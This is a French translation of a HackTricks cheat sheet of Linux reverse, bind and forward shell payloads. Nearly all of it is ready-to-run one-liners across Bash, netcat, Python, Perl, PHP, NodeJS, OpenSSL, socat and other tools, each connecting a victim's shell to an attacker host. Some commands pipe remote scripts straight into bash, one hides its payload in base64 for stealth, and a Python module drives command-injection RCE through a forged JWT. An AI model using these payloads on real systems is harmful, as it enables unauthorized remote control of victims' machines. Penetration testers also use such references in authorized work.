# <span class="translation-source-anchor" id="shells---linux"></span>Interpréteurs de commandes - Linux

{{#include ../../banners/hacktricks-training.md}}

Si vous avez des questions sur l’un de ces shells, vous pouvez les vérifier avec [explainshell](https://explainshell.com/).<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="full-tty"></span>TTY complet

**Une fois que vous obtenez un shell inversé**[ **consultez cette page pour obtenir un TTY complet**](full-ttys.md).

Les charges utiles de shell inversé de base rassemblées ci-dessous sont également documentées dans les aide-mémoire HighOn.Coffee et PayloadsAllTheThings ; vérifiez la disponibilité des interpréteurs et des utilitaires sur la cible avant d’en choisir une.<sup>[[1]](#references)[[4]](#references)</sup>

## Bash | sh

```bash
curl https://reverse-shell.sh/1.1.1.1:3000 | bash
bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1
bash -i >& /dev/udp/127.0.0.1/4242 0>&1 #UDP
0<&196;exec 196<>/dev/tcp/<ATTACKER-IP>/<PORT>; sh <&196 >&196 2>&196
exec 5<>/dev/tcp/<ATTACKER-IP>/<PORT>; while read line 0<&5; do $line 2>&5 >&5; done

#Short and bypass (credits to Dikline)
(sh)0>/dev/tcp/10.10.10.10/9091
#after getting the previous shell to get the output to execute
exec >&0
```

N’oubliez pas de vérifier les autres shells : sh, ash, bsh, csh, ksh, zsh, pdksh, tcsh et bash.

### <span class="translation-source-anchor" id="symbol-safe-shell"></span>Shell sécurisé par symboles

```bash
#If you need a more stable connection do:
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1'

#Stealthier method
#B64 encode the shell like: echo "bash -c 'bash -i >& /dev/tcp/10.8.4.185/4444 0>&1'" | base64 -w0
echo bm9odXAgYmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC44LjQuMTg1LzQ0NDQgMD4mMScK | base64 -d | bash 2>/dev/null
```

#### <span class="translation-source-anchor" id="shell-explanation"></span>Explication du shell

Les points suivants résument le comportement documenté de Bash en mode interactif et en matière de redirection :<sup>[[10]](#references)[[11]](#references)</sup>

1. **`bash -i`** : cette partie de la commande lance un shell Bash interactif (`-i`).
2. **`>&`** : cette partie de la commande est une notation abrégée pour **rediriger à la fois la sortie standard** (`stdout`) et **l’erreur standard** (`stderr`) vers la **même destination**.
3. **`/dev/tcp/<ATTACKER-IP>/<PORT>`** : il s’agit d’un fichier spécial qui **représente une connexion TCP à l’adresse IP et au port spécifiés**.
   - En **redirigeant les flux de sortie et d’erreur vers ce fichier**, la commande envoie effectivement la sortie de la session shell interactive vers la machine de l’attaquant.
4. **`0>&1`** : cette partie de la commande **redirige l’entrée standard (`stdin`) vers la même destination que la sortie standard (`stdout`)**.

### <span class="translation-source-anchor" id="create-in-file-and-execute"></span>Créer dans un fichier et exécuter

```bash
echo -e '#!/bin/bash\nbash -i >& /dev/tcp/1<ATTACKER-IP>/<PORT> 0>&1' > /tmp/sh.sh; bash /tmp/sh.sh;
wget http://<IP attacker>/shell.sh -P /tmp; chmod +x /tmp/shell.sh; /tmp/shell.sh
```

## <span class="translation-source-anchor" id="forward-shell"></span>Shell direct

Lorsqu’une exécution de code à distance (RCE) est possible, mais qu’un shell inversé est bloqué par un pare-feu, un NAT ou un filtrage sortant, un shell direct via le canal RCE peut fournir une session semi-interactive.<sup>[[12]](#references)</sup>

Un outil recommandé à cette fin est [toboggan](https://github.com/n3rada/toboggan.git), qui encapsule une primitive d’exécution de commandes dans une session interactive.<sup>[[12]](#references)</sup>

Pour utiliser toboggan, créez un module Python adapté au contexte RCE de votre système cible ; son interface de module attend une fonction `execute(command, timeout)` qui renvoie la sortie de la commande.<sup>[[12]](#references)</sup> Par exemple, un module nommé `nix.py` pourrait être structuré ainsi :

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Exécutez le module avec la syntaxe actuelle de la ligne de commande de toboggan :<sup>[[12]](#references)</sup>

```shell
toboggan nix.py
```

Cela lance la session interactive. Pour le backend intégré de Burp Suite, utilisez `toboggan --request burp_request.xml` ; pour un backend encapsulant une commande, utilisez `toboggan --exec-wrapper '<command_template>'`.<sup>[[12]](#references)</sup>

Une autre possibilité est l’implémentation de shell direct d’`IppSec` [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[13]](#references)</sup>

Vous devez modifier les éléments suivants :<sup>[[13]](#references)</sup>

- L’URL de l’hôte vulnérable
- Le préfixe et le suffixe de votre charge utile (le cas échéant)
- La méthode d’envoi de la charge utile (en-têtes ? données ? informations supplémentaires ?)

Ensuite, vous pouvez **envoyer des commandes** ou utiliser la **commande `upgrade`** pour obtenir un PTY complet ; l’implémentation interroge la sortie à intervalles d’environ 1,3 seconde.<sup>[[13]](#references)</sup>

## Netcat

```bash
nc -e /bin/sh <ATTACKER-IP> <PORT>
nc <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKER-IP> <PORT> >/tmp/f
nc <ATTACKER-IP> <PORT1>| /bin/bash | nc <ATTACKER-IP> <PORT2>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | nc <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## BusyBox

BusyBox regroupe de nombreux utilitaires dans un seul petit exécutable et est courant sur les systèmes Linux compacts ou embarqués. S’il n’y a pas de `nc` autonome, vérifiez si BusyBox le propose :<sup>[[8]](#references)[[19]](#references)</sup>

```bash
busybox --list-full | grep -E '(^|/)nc$'
busybox nc <ATTACKER-IP> <PORT> -e /bin/sh
busybox nc <ATTACKER-IP> <PORT> -e sh
```

Si `busybox nc` est disponible, mais que l’exécution interactive est instable, adaptez le schéma FIFO de la section `nc` à cette applet :<sup>[[2]](#references)[[8]](#references)</sup>

```bash
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|busybox nc <ATTACKER-IP> <PORT> >/tmp/f
```

## gsocket

Consultez les instructions officielles de déploiement à l’adresse [https://www.gsocket.io/deploy/](https://www.gsocket.io/deploy/).<sup>[[14]](#references)</sup>

```bash
bash -c "$(curl -fsSL gsocket.io/x)"
```

## Telnet

```bash
telnet <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|telnet <ATTACKER-IP> <PORT> >/tmp/f
telnet <ATTACKER-IP> <PORT> | /bin/bash | telnet <ATTACKER-IP> <PORT>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | telnet <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## Whois

**Attaquant**

```bash
while true; do nc -l <port>; done
```

Utilisez la même séquence de saisie Entrée/CTRL+D décrite dans la section Whois.<sup>[[3]](#references)</sup>

**Victime**

```bash
export X=Connected; while true; do X=`eval $(whois -h <IP> -p <Port> "Output: $X")`; sleep 1; done
```

## Python

```bash
#Linux
export RHOST="127.0.0.1";export RPORT=12345;python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
#IPv6
python -c 'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET6,socket.SOCK_STREAM);s.connect(("dead:beef:2::125c",4343,0,2));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=pty.spawn("/bin/sh");'
```

## Perl

```bash
perl -e 'use Socket;$i="<ATTACKER-IP>";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"[IPADDR]:[PORT]");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## PHP

```php
// Using 'exec' is the most common method, but assumes that the file descriptor will be 3.
// Using this method may lead to instances where the connection reaches out to the listener and then closes.
php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'

// Using 'proc_open' makes no assumptions about what the file descriptor will be.
// See https://security.stackexchange.com/a/198944 for more information
<?php $sock=fsockopen("10.0.0.1",1234);$proc=proc_open("/bin/sh -i",array(0=>$sock, 1=>$sock, 2=>$sock), $pipes); ?>

<?php exec("/bin/bash -c 'bash -i >/dev/tcp/10.10.14.8/4444 0>&1'"); ?>
```

## Java

```bash
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/ATTACKING-IP/80;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```

## Ncat

```bash
victim> ncat <ip> <port,eg.443> --ssl  -c  "bash -i 2>&1"
attacker> ncat -l <port,eg.443> --ssl
```

### <span class="translation-source-anchor" id="through-an-explicit-outbound-proxy"></span>Via un proxy sortant explicite

Si la cible peut accéder à un proxy HTTP `CONNECT` ou SOCKS, mais ne peut pas établir de connexion TCP directe avec l’écouteur, utilisez **Ncat** en mode connexion. Le proxy doit autoriser un tunnel vers l’hôte et le port d’écoute ; `CONNECT` ne relaie les octets qu’une fois la connexion établie. Un shell brut n’est donc **pas** du trafic HTTP et n’est pas chiffré simplement parce qu’il passe par un proxy HTTP.<sup>[[20]](#references)[[21]](#references)[[22]](#references)</sup>

```bash
# Attacker: expose a listener reachable from the proxy
ncat -l 443

# Target: HTTP CONNECT proxy (default proxy type)
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type http --exec "/bin/sh -i" <ATTACKER_HOST> 443

# Target: use this instead for a SOCKS5 proxy
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type socks5 --exec "/bin/sh -i" <ATTACKER_HOST> 443
```

Pour un proxy avec authentification, Ncat accepte `--proxy-auth` ou `NCAT_PROXY_AUTH` (cette dernière option évite de placer les identifiants dans les arguments de commande).<sup>[[23]](#references)</sup> Par défaut, les noms d’hôte de destination sont résolus par le proxy ; n’utilisez `--proxy-dns local` que si une résolution locale est nécessaire.<sup>[[23]](#references)</sup> Si le proxy impose TLS ou des protocoles applicatifs au-delà de `CONNECT`, utilisez un transport chiffré adapté plutôt que de supposer que le port 443 dissimule un shell brut ; consultez [le tunneling et la redirection de ports](../tunneling-and-port-forwarding.md) pour le transport basé sur WebSocket.<sup>[[22]](#references)[[24]](#references)</sup>

## Golang

```bash
echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","192.168.0.134:8080");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go
```

## Lua

```bash
#Linux
lua -e "require('socket');require('os');t=socket.tcp();t:connect('10.0.0.1','1234');os.execute('/bin/sh -i <&3 >&3 2>&3');"
#Windows & Linux
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## NodeJS

```javascript
(function(){
    var net = require("net"),
        cp = require("child_process"),
        sh = cp.spawn("/bin/sh", []);
    var client = new net.Socket();
    client.connect(8080, "10.17.26.64", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/; // Prevents the Node.js application form crashing
})();


or

require('child_process').exec('nc -e /bin/sh [IPADDR] [PORT]')
require('child_process').exec("bash -c 'bash -i >& /dev/tcp/10.10.14.2/6767 0>&1'")

or

-var x = global.process.mainModule.require
-x('child_process').exec('nc [IPADDR] [PORT] -e /bin/bash')

or

// If you get to the constructor of a function you can define and execute another function inside a string
"".sub.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()
"".__proto__.constructor.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()


or

// Abuse this syntax to get a reverse shell
var fs = this.process.binding('fs');
var fs = process.binding('fs');

or

https://gitlab.com/0x4ndr3/blog/blob/master/JSgen/JSgen.py
```

## <span class="translation-source-anchor" id="zsh-built-in-tcp"></span>Zsh (TCP intégré)

```bash
# Requires no external binaries; leverages zsh/net/tcp module
zsh -c 'zmodload zsh/net/tcp; ztcp <ATTACKER-IP> <PORT>; zsh -i <&$REPLY >&$REPLY 2>&$REPLY'
```

## Rustcat (rcat)

[https://github.com/robiot/rustcat](https://github.com/robiot/rustcat) – écouteur moderne de type netcat, écrit en Rust.<sup>[[5]](#references)</sup>

```bash
# Attacker – interactive listener with history & tab-completion
rcat listen -ib 55600

# Victim – download a Linux release binary and connect back with /bin/bash
curl -L https://github.com/robiot/rustcat/releases/download/v3.0.0/rcat-v3.0.0-linux-x86_64 -o /tmp/rcat \
  && chmod +x /tmp/rcat \
  && /tmp/rcat connect -s /bin/bash <ATTACKER-IP> 55600
```

Les fonctionnalités documentées par le projet comprennent :<sup>[[5]](#references)</sup>
- Historique des commandes et autocomplétion en mode interactif
- `-s` pour sélectionner l’exécutable du shell utilisé par `connect`

## pwncat-cs

Si vous disposez déjà d’**un shell inversé brut** , mais souhaitez un écouteur capable de configurer une session plus exploitable, `pwncat-cs` peut gérer la connexion et tenter d’obtenir un PTY distant.<sup>[[7]](#references)</sup>

```bash
# Attacker - catch a plain reverse shell and auto-upgrade it when possible
python3 -m pip install --user pwncat-cs
pwncat-cs -lp 4444

# Victim - reuse any payload from this page
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/4444 0>&1'
```

Il prend également en charge les canaux **chiffrés** `ssl-bind` et `ssl-connect`. Vous pouvez donc l’associer à des charges utiles `ncat --ssl` ou `socat OPENSSL:` lorsque le chiffrement du transport est nécessaire.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="revsh-encrypted--pivot-ready"></span>revsh (chiffré et prêt pour le pivot)

`revsh` est un petit client/serveur en C qui fournit un TTY complet par un **tunnel Diffie-Hellman chiffré** et peut, en option, attacher une interface **TUN/TAP** pour le pivotement via un VPN inversé.<sup>[[6]](#references)</sup>

```bash
# Build after preparing the OpenSSL dependency as described in the repository README
git clone https://github.com/emptymonkey/revsh && cd revsh && make

# Attacker – controller/listener on 443
revsh -c 0.0.0.0:443

# Victim – reverse shell over the encrypted tunnel
./revsh <ATTACKER-IP>:443
```

Parmi les options utiles documentées par `revsh` figurent :<sup>[[6]](#references)</sup>
- `-b` : mode shell lié (à activer aux deux extrémités)
- `-D [LHOST:]LPORT` ou `-B [RHOST:]RPORT` : redirection SOCKS dynamique 4/4a/5
- `-x` : désactive la configuration automatique des proxys, y compris la configuration TUN/TAP par défaut

Le tunnel chiffré évite d’exposer le trafic du shell en clair, mais ne contourne pas à lui seul les règles du réseau.<sup>[[6]](#references)</sup>

## OpenSSL

Cette section utilise les commandes `req`, `s_server` et `s_client` d’OpenSSL pour créer un certificat et établir un shell via TLS.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

L’attaquant (Kali)

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port>
```

La victime

```bash
#Linux - one-port TLS shell using a named pipe
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s

#If the target needs SNI / hostname validation to blend with a fronted TLS service
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -servername <DOMAIN> -verify_return_error -verify_hostname <DOMAIN> -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s
```

Vous pouvez toujours utiliser le modèle classique à **deux écouteurs** lorsque vous souhaitez séparer les canaux d’entrée et de sortie.<sup>[[16]](#references)[[17]](#references)</sup>

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

### <span class="translation-source-anchor" id="bind-shell"></span>Shell lié

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Shell inversé

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

## Awk

```bash
awk 'BEGIN {s = "/inet/tcp/0/<IP>/<PORT>"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null
```

## Finger

**Attaquant**

```bash
while true; do nc -l 79; done
```

Pour envoyer la commande, saisissez-la, appuyez sur Entrée, puis sur CTRL+D (pour arrêter STDIN).<sup>[[3]](#references)</sup>

**Victime**

```bash
export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null')`; sleep 1; done

export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null | grep '!'|sed 's/^!//')`; sleep 1; done
```

## Gawk

```bash
#!/usr/bin/gawk -f

BEGIN {
        Port    =       8080
        Prompt  =       "bkd> "

        Service = "/inet/tcp/" Port "/0/0"
        while (1) {
                do {
                        printf Prompt |& Service
                        Service |& getline cmd
                        if (cmd) {
                                while ((cmd |& getline) > 0)
                                        print $0 |& Service
                                close(cmd)
                        }
                } while (cmd != "exit")
                close(Service)
        }
}
```

## Xterm

Cela tentera de se connecter à votre système sur le port 6001.<sup>[[2]](#references)</sup>

```bash
xterm -display 10.0.0.1:1
```

Pour intercepter le shell inversé, utilisez un serveur X à l’écoute sur le port 6001, comme illustré ci-dessous.<sup>[[2]](#references)</sup>

```bash
# Authorize host
xhost +targetip
# Listen
Xnest :1
```

## Groovy

par [frohoff](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76). REMARQUE : le shell inversé Java fonctionne également avec Groovy.<sup>[[18]](#references)</sup>

```bash
String host="localhost";
int port=8044;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Antisèche sur les shells inversés : PHP, ASP, Netcat, Bash et Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [Fiche mémo sur les shells inversés](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)
- [3] [Utiliser Whois et Finger pour les shells inversés](https://tcm1911.github.io/posts/whois-and-finger-reverse-shell/)
- [4] [PayloadsAllTheThings - Fiche mémo sur les shells inversés](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [rustcat - L’écouteur de ports moderne et le shell inversé](https://github.com/robiot/rustcat)
- [6] [revsh - Un shell inversé avec prise en charge du terminal, tunnellisation des données et capacités avancées de pivotement](https://github.com/emptymonkey/revsh)
- [7] [pwncat (pwncat-cs) - plateforme de post-exploitation](https://github.com/calebstewart/pwncat)
- [8] [busybox | GTFOBins](https://gtfobins.org/gtfobins/busybox/)
- [9] [explainshell.com](https://explainshell.com/)
- [10] [Manuel de référence de Bash : redirections](https://www.gnu.org/s/bash/manual/html_node/Redirections.html)
- [11] [Manuel de référence de Bash : lancement de Bash](https://www.gnu.org/software/bash/manual/html_node/Invoking-Bash.html)
- [12] [toboggan](https://github.com/n3rada/toboggan)
- [13] [forward-shell](https://github.com/IppSec/forward-shell)
- [14] [Instructions de déploiement de Global Socket](https://www.gsocket.io/deploy/)
- [15] [openssl-req](https://docs.openssl.org/4.0/man1/openssl-req/)
- [16] [openssl-s_server](https://docs.openssl.org/master/man1/openssl-s_server/)
- [17] [openssl-s_client](https://docs.openssl.org/master/man1/openssl-s_client/)
- [18] [Shell inversé en Groovy/Java pur](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76)
- [19] [BusyBox](https://busybox.net/about.html)
- [20] [Proxy avec Ncat](https://nmap.org/ncat/guide/ncat-proxy.html)
- [21] [Exécution de commandes avec Ncat](https://nmap.org/ncat/guide/ncat-exec.html)
- [22] [RFC 9110 : CONNECT](https://www.rfc-editor.org/rfc/rfc9110.html#section-9.3.6)
- [23] [Guide de référence de Ncat](https://nmap.org/book/ncat-man.html)
- [24] [Fichier README de wstunnel](https://github.com/erebe/wstunnel/blob/main/README.md)

{{#include ../../banners/hacktricks-training.md}}
